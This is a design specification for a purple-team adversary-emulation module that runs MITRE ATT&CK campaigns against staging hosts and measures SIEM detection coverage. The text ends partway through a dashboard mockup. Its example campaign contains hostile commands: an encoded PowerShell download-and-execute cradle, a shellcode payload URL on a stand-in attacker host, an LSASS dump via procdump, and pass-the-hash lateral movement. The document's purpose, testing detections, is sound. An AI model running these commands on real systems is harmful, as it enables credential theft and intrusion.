# 05 — Automated Adversary Emulation (Purple Team)

- **Impact:** ★★★ (Validates detection coverage against real TTPs)
- **Effort:** 3/5
- **Risk:** 🟡 Medium (Active attacks may trigger production alerts; sandbox gating required)
- **New Module:** `backend/security-orchestrator/purple-team/`
- **Depends on:** Caldera (or custom executor), MITRE ATT&CK API, SIEM search API, Alert API

---

## 1. Overview

The **Automated Adversary Emulation** module turns threatPulse into a continuous purple-team platform. Instead of manually running Atomic Red Team tests and checking SIEM dashboards, an analyst defines a campaign of MITRE ATT&CK techniques, the system executes the attacks against staging or sandboxed targets, queries the SIEM to determine whether each step was detected, and produces a coverage report with gap analysis and rule recommendations.

This closes the feedback loop between detection engineering and offensive testing — every rule change can be validated automatically, every new threat intel report can be translated into an emulation campaign, and coverage gaps surface as actionable recommendations with ready-to-deploy SIEM queries.

---

## 2. Architecture

```
┌──────────────────────────────────────────────────────────────────────────────────┐
│                         ATTACK INTELLIGENCE LAYER                                 │
│                                                                                   │
│  ┌─────────────────────────┐    ┌──────────────────────────────────────────────┐ │
│  │   MITRE ATT&CK API      │    │   Threat Intel Feed (CVE → TTP Mapping)      │ │
│  │   (attack.mitre.org)    │    │   (internal TI enrichment service)            │ │
│  └───────────┬─────────────┘    └──────────────────────┬───────────────────────┘ │
│              │                                         │                          │
│              │  Fetch TTP metadata,                     │  Map CVEs to ATT&CK    │
│              │  detection rules                         │  techniques             │
│              ▼                                         ▼                          │
└──────────────────────────────────────────────────────────────────────────────────┘

┌──────────────────────────────────────────────────────────────────────────────────┐
│                         CAMPAIGN GENERATOR                                         │
│                                                                                   │
│  ┌──────────────────────────────────────────────────────────────────────────────┐ │
│  │  Campaign Builder                                                             │ │
│  │  - Loads campaign JSON (user-written OR auto-generated from TI feed)         │ │
│  │  - Validates TTP IDs against local MITRE cache                                │ │
│  │  - Resolves executor plugins (caldera / atomic / custom / manual)            │ │
│  │  - Assigns campaign_id, timestamps, step ordering + dependency DAG           │ │
│  │  - Persists to PostgreSQL (campaigns, campaign_steps)                         │ │
│  └──────────────────────────────────────────┬───────────────────────────────────┘ │
│                                              │                                     │
│                                              ▼                                     │
│  ┌──────────────────────────────────────────────────────────────────────────────┐ │
│  │  Campaign Scheduler                                                           │ │
│  │  - Manages execution window (immediate / cron / delayed)                      │ │
│  │  - Enforces rate limits (N steps/minute to avoid SIEM flooding)              │ │
│  │  - Handles failure: stop-on-fail / continue-on-fail / retry                   │ │
│  │  - Emits campaign_step.status updates via Redis Pub/Sub                      │ │
│  └──────────────────────────────────────────┬───────────────────────────────────┘ │
└────────────────────────────────────────────┼──────────────────────────────────────┘
                                              │
                                              ▼
┌──────────────────────────────────────────────────────────────────────────────────┐
│                         EXECUTION LAYER                                           │
│                                                                                   │
│  ┌──────────────┐  ┌──────────────┐  ┌──────────────┐  ┌──────────────────────┐ │
│  │  Caldera     │  │  Atomic      │  │  Custom      │  │  Manual (analyst     │ │
│  │  Executor    │  │  Red Team    │  │  Executor    │  │  executes, reports   │ │
│  │              │  │  Executor    │  │  (SSH/API)   │  │  back)               │ │
│  └──────┬───────┘  └──────┬───────┘  └──────┬───────┘  └──────────┬───────────┘ │
│         │                 │                 │                      │             │
│         │  Caldera REST   │  Local spawn    │  SSH / Ansible /    │  Manual      │
│         │  API (remote    │  or Docker      │  HTTP callback      │  webhook     │
│         │  agents)        │  container      │                     │  input       │
│         ▼                 ▼                 ▼                     ▼             │
│  ┌──────────────────────────────────────────────────────────────────────────────┐ │
│  │                        Attack Execution Result Bus                           │ │
│  │  - Normalises output format across all executors                             │ │
│  │  - Records: step_id, success, stdout, stderr, start_time, end_time, pid     │ │
│  │  - Publishes to Redis CHANNEL: purple:execution:completed                    │ │
│  └──────────────────────────────────────────┬───────────────────────────────────┘ │
└────────────────────────────────────────────┼──────────────────────────────────────┘
                                              │
                                              ▼
┌──────────────────────────────────────────────────────────────────────────────────┐
│                         DETECTION COVERAGE ENGINE                                  │
│                                                                                   │
│  ┌──────────────────────────────────────────────────────────────────────────────┐ │
│  │  SIEM Query Builder                                                           │
│  │  - For each campaign step, resolves expected_alerts → SIEM search queries    │ │
│  │  - Supports: OpenSearch DSL, Splunk SPL, Azure Sentinel KQL                  │ │
│  │  - Generates time-bounded queries (execution_time - slack to execution +     │ │
│  │    lookahead)                                                                │ │
│  └──────────────────────────────────────────┬───────────────────────────────────┘ │
│                                              │                                     │
│                                              ▼                                     │
│  ┌──────────────────────────────────────────────────────────────────────────────┐ │
│  │  SIEM Search Executor                                                        │ │
│  │  - Executes queries against configured SIEM backend                          │ │
│  │  - Retries on timeout with exponential backoff                               │ │
│  │  - Parses results: alert_id, rule_name, severity, timestamp, source, dest   │ │
│  └──────────────────────────────────────────┬───────────────────────────────────┘ │
│                                              │                                     │
│                                              ▼                                     │
│  ┌──────────────────────────────────────────────────────────────────────────────┐ │
│  │  Coverage Analyzer                                                            │ │
│  │  - For each step: did ANY alert fire within the detection window?             │ │
│  │  - Computes: detection_latency = alert_time - execution_time                  │ │
│  │  - Computes: severity_match (expected vs actual severity)                     │ │
│  │  - Computes: coverage_per_technique = detected_steps / total_steps           │ │
│  │  - Computes: coverage_per_tactic (aggregate)                                  │ │
│  │  - Computes: overall_coverage = weighted avg across all tactics              │ │
│  │  - Flags: false positive alerts (alert without matching TTP execution)      │ │
│  │  - Flags: missed detections (TTP executed but no alert)                      │ │
│  └──────────────────────────────────────────┬───────────────────────────────────┘ │
└────────────────────────────────────────────┼──────────────────────────────────────┘
                                              │
                                              ▼
┌──────────────────────────────────────────────────────────────────────────────────┐
│                         REPORT GENERATOR                                          │
│                                                                                   │
│  ┌──────────────────────────────────────────────────────────────────────────────┐ │
│  │  Coverage Report Builder                                                      │ │
│  │  - Assembles JSON report (see §5 for schema)                                 │ │
│  │  - Computes trend from historical campaign runs (campaign_id lineage)        │ │
│  │  - Generates recommendations with SIEM rule templates                        │ │
│  │  - Persists report to PostgreSQL (campaign_reports)                          │ │
│  └──────────────────────────────────────────┬───────────────────────────────────┘ │
│                                              │                                     │
│                                              ▼                                     │
│  ┌──────────────────────────────────────────────────────────────────────────────┐ │
│  │  Notification Dispatcher                                                     │ │
│  │  - Sends campaign summary to SOC Slack channel                               │ │
│  │  - Attaches PDF report if configured                                          │ │
│  │  - Fires alert if coverage dropped below threshold                           │ │
│  └──────────────────────────────────────────────────────────────────────────────┘ │
└──────────────────────────────────────────────────────────────────────────────────┘

                              │
                              ▼
┌──────────────────────────────────────────────────────────────────────────────────┐
│                         API LAYER (FastAPI)                                       │
│                                                                                   │
│  ┌────────────────────┐  ┌────────────────────┐  ┌────────────────────────────┐ │
│  │  POST   /api/purple│  │  GET    /api/purple │  │  GET /api/purple/campaigns │ │
│  │  /campaigns        │  │  /campaigns/        │  │  /:id/report               │ │
│  │  (create + start)  │  │  :id (status+steps) │  │  (coverage report)          │ │
│  └────────────────────┘  └────────────────────┘  └────────────────────────────┘ │
│  ┌────────────────────┐  ┌────────────────────┐  ┌────────────────────────────┐ │
│  │  POST   /api/purple│  │  GET    /api/purple │  │  GET /api/purple/tactics   │ │
│  │  /campaigns/       │  │  /campaigns/history │  │  /:tactic/coverage         │ │
│  │  :id/abort         │  │  (paginated list)   │  │  (per-tactic drilldown)    │ │
│  └────────────────────┘  └────────────────────┘  └────────────────────────────┘ │
└──────────────────────────────────────────────────────────────────────────────────┘

                              │
                              ▼
┌──────────────────────────────────────────────────────────────────────────────────┐
│                         DATABASE (PostgreSQL)                                     │
│                                                                                   │
│  campaigns  │  campaign_steps  │  campaign_executions  │  campaign_reports       │
│  campaign_id │  step_id (UUID)  │  execution_id (UUID)  │  report_id (UUID)       │
│  name        │  campaign_id     │  step_id              │  campaign_id            │
│  description │  ttp_id          │  executor             │  report_data (JSONB)    │
│  created_by  │  executor        │  status               │  overall_coverage       │
│  status      │  params (JSONB)  │  started_at           │  trend (JSONB)          │
│  schedule    │  depends_on[]    │  finished_at          │  generated_at           │
│  target_env  │  expected_alerts │  result (JSONB)       │                         │
│              │  severity        │                       │                         │
└──────────────────────────────────────────────────────────────────────────────────┘
```

---

## 3. Campaign Definition

Campaigns are defined as JSON documents. Each campaign contains metadata, an ordered (or DAG-structured) list of attack steps, a target environment spec, and expected detection outcomes.

### Full Example

```json
{
  "campaign": {
    "name": "FIN7-Style Ransomware Drill",
    "description": "Emulates FIN7 initial access, persistence, lateral movement, and ransomware deployment. Validates EDR, NDR, and SIEM rule coverage.",
    "created_by": "jdoe@soc.works",
    "target_environment": {
      "type": "staging",
      "hosts": ["win10-quest-01", "srv-dc-01", "srv-sql-01"],
      "credentials_vault": "vault://purple-team/fin7-drill",
      "network_segment": "10.88.100.0/24"
    },
    "schedule": {
      "type": "immediate"
    },
    "failure_mode": "continue-on-fail",
    "detection_slack_seconds": 120,
    "steps": [
      {
        "step_id": "step-001",
        "description": "Spearphish user with malicious macro-enabled document",
        "ttp_id": "T1566.001",
        "tactic": "initial-access",
        "platforms": ["windows"],
        "executor": "caldera",
        "ability_id": "9b1b2f8c-7c3a-4e1a-8b3f-9c5d6e7f8a9b",
        "params": {
          "template": "invoice-macro.docm",
          "payload_url": "http://malicious-payload-bucket.s3/shellcode.bin",
          "recipient": "analyst-alert@simulated-org.local"
        },
        "depends_on": [],
        "expected_alerts": [
          {
            "rule_name": "Office File Downloaded from Internet",
            "severity": "medium",
            "max_latency_seconds": 30
          },
          {
            "rule_name": "Macro Execution from Suspicious Document",
            "severity": "high",
            "max_latency_seconds": 60
          }
        ]
      },
      {
        "step_id": "step-002",
        "description": "PowerShell download cradle and execution",
        "ttp_id": "T1059.001",
        "tactic": "execution",
        "platforms": ["windows"],
        "executor": "caldera",
        "ability_id": "d1e2f3a4-5b6c-7d8e-9f0a-1b2c3d4e5f6a",
        "params": {
          "command": "powershell -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AMQAwAC4AOAA4AC4AMQAwADAALgAyAC8AYgBlAGEAYwBvAG4AJwApAA==",
          "execution_timeout": 30
        },
        "depends_on": ["step-001"],
        "expected_alerts": [
          {
            "rule_name": "Suspicious PowerShell Command Line",
            "severity": "high",
            "max_latency_seconds": 15
          },
          {
            "rule_name": "PowerShell Download From Remote Host",
            "severity": "critical",
            "max_latency_seconds": 30
          }
        ]
      },
      {
        "step_id": "step-003",
        "description": "LSASS dump via procdump (credential access)",
        "ttp_id": "T1003.001",
        "tactic": "credential-access",
        "platforms": ["windows"],
        "executor": "caldera",
        "ability_id": "e3f4a5b6-7c8d-9e0f-1a2b-3c4d5e6f7a8b",
        "params": {
          "tool": "procdump",
          "arguments": "-ma lsass.exe lsass.dmp",
          "destination": "C:\\Windows\\Temp\\lsass.dmp"
        },
        "depends_on": ["step-002"],
        "expected_alerts": [
          {
            "rule_name": "LSASS Process Access",
            "severity": "critical",
            "max_latency_seconds": 10
          },
          {
            "rule_name": "Suspicious File Written to Temp",
            "severity": "medium",
            "max_latency_seconds": 30
          },
          {
            "rule_name": "Credential Theft via Procdump",
            "severity": "critical",
            "max_latency_seconds": 20
          }
        ]
      },
      {
        "step_id": "step-004",
        "description": "SMB lateral movement to domain controller via Pass-the-Hash",
        "ttp_id": "T1550.002",
        "tactic": "lateral-movement",
        "platforms": ["windows"],
        "executor": "caldera",
        "ability_id": "f5a6b7c8-9d0e-1f2a-3b4c-5d6e7f8a9b0c",
        "params": {
          "tool": "impacket-wmiexec",
          "target_host": "srv-dc-01",
          "hash": "HASH_FROM_STEP_003",
          "command": "powershell -enc <encoded_c2_payload>"
        },
        "depends_on": ["step-003"],
        "expected_alerts": [
          {
            "rule_name": "Pass-the-Hash Detected",
            "severity": "critical",
            "max_latency_seconds": 15
          },
          {
            "rule_name": "WMI Lateral Movement",
            "severity": "high",
            "max_latency_seconds": 30
          },
          {
            "rule_name": "Anomalous Admin Session",
            "severity": "medium",
            "max_latency_seconds": 60
          }
        ]
      },
      {
        "step_id": "step-005",
        "description": "Stage ransomware binary and encrypt test files on DC",
        "ttp_id": "T1486",
        "tactic": "impact",
        "platforms": ["windows"],
        "executor": "custom",
        "executor_plugin": "ransomware-simulator",
        "params": {
          "binary_source": "s3://threatpulse-purple/bin/ransom-sim.exe",
          "target_paths": ["\\\\srv-dc-01\\C$\\TestData\\"],
          "file_extensions": [".docx", ".xlsx", ".pdf"],
          "encryption_key": "test-key-do-not-use-in-prod",
          "dry_run": true
        },
        "depends_on": ["step-004"],
        "expected_alerts": [
          {
            "rule_name": "Ransomware File Rename Pattern",
            "severity": "critical",
            "max_latency_seconds": 10
          },
          {
            "rule_name": "Large-Scale File Encryption",
            "severity": "critical",
            "max_latency_seconds": 30
          },
          {
            "rule_name": "Ransomware Readme Dropped",
            "severity": "high",
            "max_latency_seconds": 60
          }
        ]
      }
    ],
    "cleanup_steps": [
      {
        "step_id": "cleanup-001",
        "description": "Remove dropped artifacts from all hosts",
        "executor": "caldera",
        "ability_id": "cleanup-ability-id",
        "params": {
          "files": ["C:\\Windows\\Temp\\lsass.dmp", "C:\\Users\\Public\\invoice-macro.docm"],
          "registry_keys": ["HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\MaliciousUpdater"]
        }
      }
    ]
  }
}
```

### Step Fields Reference

| Field | Type | Required | Description |
|-------|------|----------|-------------|
| `step_id` | string | yes | Unique step identifier within campaign |
| `description` | string | yes | Human-readable description |
| `ttp_id` | string | yes | MITRE ATT&CK technique ID (e.g. T1566.001) |
| `tactic` | string | yes | ATT&CK tactic category |
| `platforms` | string[] | yes | Target platforms (windows, linux, macos) |
| `executor` | enum | yes | One of: `caldera`, `atomic`, `custom`, `manual` |
| `ability_id` | string | no | Caldera-specific ability UUID (if executor=caldera) |
| `executor_plugin` | string | no | Plugin name for custom executor |
| `params` | object | yes | Executor-specific parameters |
| `depends_on` | string[] | no | Step IDs that must complete before this one |
| `expected_alerts` | array | yes | Expected detection outcomes (see below) |

### expected_alerts Entry

| Field | Type | Required | Description |
|-------|------|----------|-------------|
| `rule_name` | string | yes | Name of the SIEM/EDR rule that should fire |
| `severity` | enum | yes | Expected alert severity: `low`, `medium`, `high`, `critical` |
| `max_latency_seconds` | int | yes | Max acceptable delay between execution and alert generation |

---

## 4. Detection Coverage Engine

The Detection Coverage Engine is the core analytical component. It runs after each campaign step executes (or after a full campaign completes, depending on configuration) and answers one question: **did our detection stack catch this attack?**

### 4.1 SIEM Query Resolution

For each `expected_alerts` entry in a campaign step, the engine resolves the rule name to one or more SIEM queries. Resolution is configurable per SIEM backend.

**OpenSearch (default)**
```json
{
  "query": {
    "bool": {
      "must": [
        { "term": { "rule_name.keyword": "LSASS Process Access" } },
        { "range": {
            "@timestamp": {
              "gte": "{{execution_time_minus_120s}}",
              "lte": "{{execution_time_plus_300s}}"
            }
          }
        },
        { "terms": { "source_ip": ["{{target_host_ips}}"] } }
      ]
    }
  }
}
```

**Splunk SPL**
```spl
index=main sourcetype="stash:search:alert"
rule_name="LSASS Process Access"
earliest="{{execution_epoch - 120}}"
latest="{{execution_epoch + 300}}"
source_ip IN ({{target_host_ips}})
```

**Azure Sentinel KQL**
```kql
Alert
| where RuleName == "LSASS Process Access"
| where TimeGenerated between (datetime({{execution_time_iso}}) .. datetime({{execution_time_iso}}) + 5m)
| where SourceIP in ({{target_host_ips}})
```

### 4.2 Detection Window Calculation

```
detection_window_start = step_execution_time - slack_seconds
detection_window_end   = step_execution_time + max(max_latency_seconds) + grace_seconds
```

Where:
- `slack_seconds` = campaign-level `detection_slack_seconds` (default 120) — accounts for clock skew between executor host and SIEM
- `max_latency_seconds` = the largest `max_latency_seconds` across all expected alerts for this step
- `grace_seconds` = 60 — additional buffer for SIEM ingestion delays

### 4.3 Coverage Analysis Algorithm

```
for each campaign_step:
    for each expected_alert in campaign_step.expected_alerts:
        query_results = execute_siem_query(expected_alert.rule_name, detection_window)
        
        if query_results is empty:
            mark as MISSED
            continue
        
        best_match = query_results[0]  // earliest matching alert
        
        detection_latency = best_match.timestamp - step_execution_time
        severity_match = (best_match.severity == expected_alert.severity)
        within_sla = (detection_latency <= expected_alert.max_latency_seconds)
        
        record finding:
            expected_alert.rule_name
            detected: true
            detection_latency_seconds: detection_latency
            severity_match: severity_match
            within_sla: within_sla
            matched_alert_id: best_match.alert_id
            matched_alert_severity: best_match.severity
    
    technique_id = step.ttp_id
    technique_detected = any(expected_alert.detected for step)
    technique_missed_count = count(expected_alert where not detected)

tactic_coverage[tactic] = detected_steps / total_steps
overall_coverage = weighted_avg(tactic_coverage, weight = 1.0 per tactic)
```

### 4.4 Coverage Metrics

| Metric | Formula | Description |
|--------|---------|-------------|
| **Overall Coverage** | `detected_alerts / total_expected_alerts` | Broadest measure; includes all steps |
| **Technique Coverage** | `detected_steps_for_technique / total_steps_for_technique` | Per-technique granularity |
| **Tactic Coverage** | `(Σ technique_coverage_per_tactic) / techniques_in_tactic` | Aggregated to MITRE tactics |
| **Detection Latency** | `avg(detection_latency_seconds)` | Mean time to detect across all alerts |
| **Severity Accuracy** | `severity_matched_alerts / total_detected_alerts` | How often severity classification matched expectation |
| **SLA Adherence** | `alerts_within_sla / total_detected_alerts` | Percentage of detections meeting latency targets |
| **False Positive Rate** | `alerts_without_matching_step / total_alerts_in_window` | Alert noise during campaign window |

### 4.5 Historical Trend

The engine loads the previous N campaign reports for the same tactic set to compute a trend:

```json
{
  "trend": {
    "direction": "improving",
    "delta_percentage": "+12.3",
    "previous_coverage": 71.4,
    "current_coverage": 83.7,
    "history": [
      { "campaign_id": "camp-001", "coverage": 55.2, "report_date": "2026-04-01T00:00:00Z" },
      { "campaign_id": "camp-003", "coverage": 63.8, "report_date": "2026-04-15T00:00:00Z" },
      { "campaign_id": "camp-007", "coverage": 71.4, "report_date": "2026-05-01T00:00:00Z" },
      { "campaign_id": "camp-012", "coverage": 83.7, "report_date": "2026-05-22T00:00:00Z" }
    ]
  }
}
```

---

## 5. Coverage Report

The full coverage report is returned by `GET /api/purple/campaigns/:id/report`.

### JSON Schema

```json
{
  "report_id": "rpt-20260522-001",
  "campaign_id": "camp-012",
  "campaign_name": "FIN7-Style Ransomware Drill",
  "generated_at": "2026-05-22T14:30:00Z",
  "overall_coverage": 83.7,
  "trend": {
    "direction": "improving",
    "delta_percentage": "+12.3",
    "previous_report_id": "rpt-20260501-001",
    "previous_coverage": 71.4,
    "history": [
      { "campaign_id": "camp-001", "coverage": 55.2, "report_date": "2026-04-01T00:00:00Z" },
      { "campaign_id": "camp-003", "coverage": 63.8, "report_date": "2026-04-15T00:00:00Z" },
      { "campaign_id": "camp-007", "coverage": 71.4, "report_date": "2026-05-01T00:00:00Z" }
    ]
  },
  "summary": {
    "techniques_tested": 5,
    "techniques_detected": 4,
    "techniques_missed": 1,
    "total_expected_alerts": 13,
    "alerts_fired": 10,
    "alerts_missed": 3,
    "avg_detection_latency_seconds": 18.4,
    "severity_accuracy_pct": 80.0,
    "sla_adherence_pct": 76.9
  },
  "techniques": [
    {
      "ttp_id": "T1566.001",
      "tactic": "initial-access",
      "technique_name": "Spearphishing Attachment",
      "executed": true,
      "status": "detected",
      "steps": [
        {
          "step_id": "step-001",
          "detected": true,
          "execution_time": "2026-05-22T14:00:05Z",
          "expected_alerts": 2,
          "alerts_fired": 1,
          "alerts": [
            {
              "rule_name": "Office File Downloaded from Internet",
              "expected_severity": "medium",
              "detected": true,
              "matched_alert_id": "alert-99821",
              "matched_severity": "medium",
              "detection_latency_seconds": 22,
              "within_sla": true
            },
            {
              "rule_name": "Macro Execution from Suspicious Document",
              "expected_severity": "high",
              "detected": false,
              "matched_alert_id": null,
              "matched_severity": null,
              "detection_latency_seconds": null,
              "within_sla": false
            }
          ]
        }
      ]
    },
    {
      "ttp_id": "T1059.001",
      "tactic": "execution",
      "technique_name": "PowerShell",
      "executed": true,
      "status": "detected",
      "steps": [
        {
          "step_id": "step-002",
          "detected": true,
          "execution_time": "2026-05-22T14:05:12Z",
          "expected_alerts": 2,
          "alerts_fired": 2,
          "alerts": [
            {
              "rule_name": "Suspicious PowerShell Command Line",
              "expected_severity": "high",
              "detected": true,
              "matched_alert_id": "alert-99901",
              "matched_severity": "high",
              "detection_latency_seconds": 8,
              "within_sla": true
            },
            {
              "rule_name": "PowerShell Download From Remote Host",
              "expected_severity": "critical",
              "detected": true,
              "matched_alert_id": "alert-99903",
              "matched_severity": "critical",
              "detection_latency_seconds": 12,
              "within_sla": true
            }
          ]
        }
      ]
    },
    {
      "ttp_id": "T1003.001",
      "tactic": "credential-access",
      "technique_name": "LSASS Memory Dumping",
      "executed": true,
      "status": "detected",
      "steps": [
        {
          "step_id": "step-003",
          "detected": true,
          "execution_time": "2026-05-22T14:10:33Z",
          "expected_alerts": 3,
          "alerts_fired": 3,
          "alerts": [
            {
              "rule_name": "LSASS Process Access",
              "expected_severity": "critical",
              "detected": true,
              "matched_alert_id": "alert-100012",
              "matched_severity": "critical",
              "detection_latency_seconds": 5,
              "within_sla": true
            },
            {
              "rule_name": "Suspicious File Written to Temp",
              "expected_severity": "medium",
              "detected": true,
              "matched_alert_id": "alert-100015",
              "matched_severity": "low",
              "detection_latency_seconds": 18,
              "within_sla": true,
              "severity_mismatch": true,
              "expected_severity": "medium",
              "actual_severity": "low"
            },
            {
              "rule_name": "Credential Theft via Procdump",
              "expected_severity": "critical",
              "detected": true,
              "matched_alert_id": "alert-100020",
              "matched_severity": "critical",
              "detection_latency_seconds": 7,
              "within_sla": true
            }
          ]
        }
      ]
    },
    {
      "ttp_id": "T1550.002",
      "tactic": "lateral-movement",
      "technique_name": "Pass the Hash",
      "executed": true,
      "status": "detected",
      "steps": [
        {
          "step_id": "step-004",
          "detected": true,
          "execution_time": "2026-05-22T14:15:01Z",
          "expected_alerts": 3,
          "alerts_fired": 3,
          "alerts": [
            {
              "rule_name": "Pass-the-Hash Detected",
              "expected_severity": "critical",
              "detected": true,
              "matched_alert_id": "alert-100201",
              "matched_severity": "critical",
              "detection_latency_seconds": 3,
              "within_sla": true
            },
            {
              "rule_name": "WMI Lateral Movement",
              "expected_severity": "high",
              "detected": true,
              "matched_alert_id": "alert-100205",
              "matched_severity": "high",
              "detection_latency_seconds": 9,
              "within_sla": true
            },
            {
              "rule_name": "Anomalous Admin Session",
              "expected_severity": "medium",
              "detected": true,
              "matched_alert_id": "alert-100210",
              "matched_severity": "medium",
              "detection_latency_seconds": 45,
              "within_sla": true
            }
          ]
        }
      ]
    },
    {
      "ttp_id": "T1486",
      "tactic": "impact",
      "technique_name": "Data Encrypted for Impact",
      "executed": true,
      "status": "missed",
      "steps": [
        {
          "step_id": "step-005",
          "detected": false,
          "execution_time": "2026-05-22T14:20:18Z",
          "expected_alerts": 3,
          "alerts_fired": 0,
          "alerts": [
            {
              "rule_name": "Ransomware File Rename Pattern",
              "expected_severity": "critical",
              "detected": false,
              "matched_alert_id": null,
              "matched_severity": null,
              "detection_latency_seconds": null,
              "within_sla": false
            },
            {
              "rule_name": "Large-Scale File Encryption",
              "expected_severity": "critical",
              "detected": false,
              "matched_alert_id": null,
              "matched_severity": null,
              "detection_latency_seconds": null,
              "within_sla": false
            },
            {
              "rule_name": "Ransomware Readme Dropped",
              "expected_severity": "high",
              "detected": false,
              "matched_alert_id": null,
              "matched_severity": null,
              "detection_latency_seconds": null,
              "within_sla": false
            }
          ]
        }
      ]
    }
  ],
  "tactic_coverage_matrix": [
    {
      "tactic": "initial-access",
      "techniques_tested": 1,
      "techniques_detected": 1,
      "coverage_pct": 100.0,
      "severity": "yellow",
      "gap_severity": "none"
    },
    {
      "tactic": "execution",
      "techniques_tested": 1,
      "techniques_detected": 1,
      "coverage_pct": 100.0,
      "severity": "green",
      "gap_severity": "none"
    },
    {
      "tactic": "credential-access",
      "techniques_tested": 1,
      "techniques_detected": 1,
      "coverage_pct": 100.0,
      "severity": "green",
      "gap_severity": "none"
    },
    {
      "tactic": "lateral-movement",
      "techniques_tested": 1,
      "techniques_detected": 1,
      "coverage_pct": 100.0,
      "severity": "green",
      "gap_severity": "none"
    },
    {
      "tactic": "impact",
      "techniques_tested": 1,
      "techniques_detected": 0,
      "coverage_pct": 0.0,
      "severity": "red",
      "gap_severity": "critical"
    }
  ],
  "recommendations": [
    {
      "severity": "critical",
      "category": "missing_detection",
      "tactic": "impact",
      "technique": "T1486",
      "title": "No detection for ransomware file rename pattern",
      "description": "Step 'Ransomware file rename pattern' (T1486) executed successfully but no alert fired. The SIEM has no rule matching '.locked' file extensions created by the ransomware simulator.",
      "rule_template": {
        "title": "Ransomware File Extension Detection",
        "platform": "opensearch",
        "query": {
          "query": {
            "bool": {
              "must": [
                { "query_string": {
                    "default_field": "file_name",
                    "query": "*.locked OR *.encrypted OR *.crypted OR *.cryptolocker OR *.[0-9a-f]{16}"
                  }
                },
                { "term": { "event_category": "file_create" } },
                { "range": {
                    "@timestamp": {
                      "gte": "now-1h",
                      "lte": "now"
                    }
                  }
                }
              ]
            }
          }
        },
        "actions": ["slack_notify", "create_incident"],
        "severity": "critical",
        "mitre_ttp": ["T1486"]
      }
    },
    {
      "severity": "high",
      "category": "missing_detection",
      "tactic": "impact",
      "technique": "T1486",
      "title": "No detection for large-scale file encryption",
      "description": "No alert fired for bulk file encryption events. Consider adding a rule that detects high-frequency file modifications with entropy changes.",
      "rule_template": {
        "title": "Bulk File Encryption Detection",
        "platform": "opensearch",
        "query": {
          "query": {
            "bool": {
              "must": [
                { "term": { "event_category": "file_modify" } },
                { "range": { "file_entropy": { "gte": 7.5 } } },
                { "range": { "file_count": { "gte": 50 } } }
              ],
              "filter": [
                { "range": { "@timestamp": { "gte": "now-1h" } } }
              ]
            }
          }
        },
        "actions": ["slack_notify", "create_incident"],
        "severity": "high",
        "mitre_ttp": ["T1486"]
      }
    },
    {
      "severity": "medium",
      "category": "severity_mismatch",
      "tactic": "credential-access",
      "technique": "T1003.001",
      "title": "Severity mismatch: 'Suspicious File Written to Temp' should be medium, got low",
      "description": "The rule 'Suspicious File Written to Temp' fired as 'low' but was expected as 'medium'. Consider adjusting the rule severity mapping for lsass.dmp writes to Temp.",
      "rule_template": null
    }
  ]
}
```

### Report Field Reference

| Field | Description |
|-------|-------------|
| `overall_coverage` | Weighted average of tactic-level coverage percentages (0–100) |
| `trend.direction` | `improving`, `declining`, `stable` |
| `trend.delta_percentage` | Signed change from previous report (e.g. `+12.3`, `-5.1`) |
| `summary.techniques_tested` | Count of unique TTPs executed |
| `summary.techniques_detected` | Count where >=1 expected alert fired |
| `summary.techniques_missed` | Count where zero expected alerts fired |
| `summary.avg_detection_latency_seconds` | Mean seconds from execution to alert creation |
| `techniques[].status` | `detected`, `missed`, `partial` |
| `tactic_coverage_matrix[].gap_severity` | `none`, `low`, `medium`, `high`, `critical` — based on lowest-coverage technique in tactic |
| `recommendations[].category` | `missing_detection`, `latency_sla_breach`, `severity_mismatch`, `false_positive` |
| `recommendations[].rule_template` | Ready-to-import SIEM query fragment for gap remediation |

---

## 6. Frontend Design

### Page: `/purple-team` — Purple Team Dashboard

```
┌──────────────────────────────────────────────────────────────────────────────────┐
│  threatPulse  │  Purple Team                                   ▷ Run Campaign    │
│  ─────────────────────────────────────────────────────────────────────────────── │
│  │ Campaign: FIN7-Style Ransomware Drill  │  Status: ● Completed  │  Actions ▼  │
│  │ Generated: 2026-05-22T14:30:00Z        │  Campaign ID: camp-012│             │
│  └────────────────────────────────────────────────────────────────────────────── │
│                                                                                   │
│  ┌──────────────────────────────────────────────────────────────────────────┐    │
│  │  DETECTION COVERAGE                               ╔══════╗               │    │
│  │                                                   ║ 83.7%║  ▲ +12.3%     │    │
│  │  ████████████████████████████████████░░░░░░░░    ╚══════╝  improving     │    │
│  │  ───────────────────────────────────────────                              │    │
│  │  Techniques Tested: 5  │  Detected: 4  │  Missed: 1  │  Avg Latency: 18s │    │
│  └──────────────────────────────────────────────────────────────────────────┘    │
│                                                                                   │
│  ┌──────────────────────────────────────────────────────────────────────────┐    │
│  │  MITRE ATT&CK COVERAGE HEATMAP                               ⚙ Configure │    │
│  │                                                                           │    │
│  │  ┌────────┬────────┬────────┬────────┬───────┬───────┬───────┬────────┐  │    │
│  │  │ Recon  │Resourc │Initial │Execut  │Persis │Priv   │Defense│Credent │  │    │
│  │  │        │e Dev   │Access  │ion     │tence  │Escalat│Evasion│ial     │  │    │
│  │  ├────────┼────────┼────────┼────────┼───────┼───────┼───────┼────────┤  │    │
│  │  │   —    │   —    │ T1566  │ T1059  │   —   │   —   │   —   │ T1003  │  │    │
│  │  │        │        │ .001   │ .001   │       │       │       │ .001   │  │    │
│  │  │        │        │ 🟢100% │ 🟢100% │       │       │       │ 🟢100% │  │    │
│  │  ├────────┼────────┼────────┼────────┼───────┼───────┼───────┼────────┤  │    │
│  │  │ Discov │Lateral │Collect │Command │Exfilt │Impact │       │        │  │    │
│  │  │ ery    │Move    │ion     │&Ctrl   │ration │       │       │        │  │    │
│  │  ├────────┼────────┼────────┼────────┼───────┼───────┼───────┼────────┤  │    │
│  │  │   —    │ T1550  │   —    │   —    │   —   │ T1486 │       │        │  │    │
│  │  │        │ .002   │        │        │       │       │       │        │  │    │
│  │  │        │ 🟢100% │        │        │       │ 🔴 0% │       │        │  │    │
│  │  └────────┴────────┴────────┴────────┴───────┴───────┴───────┴────────┘  │    │
│  │                                                                           │    │
│  │  Color Legend:  🟢 >=80%  🟡 50–79%  🟠 25–49%  🔴 <25%  ⚫ Not Tested  │    │
│  └──────────────────────────────────────────────────────────────────────────┘    │
│                                                                                   │
│  ┌──────────────────────────────────────────────────────────────────────────┐    │
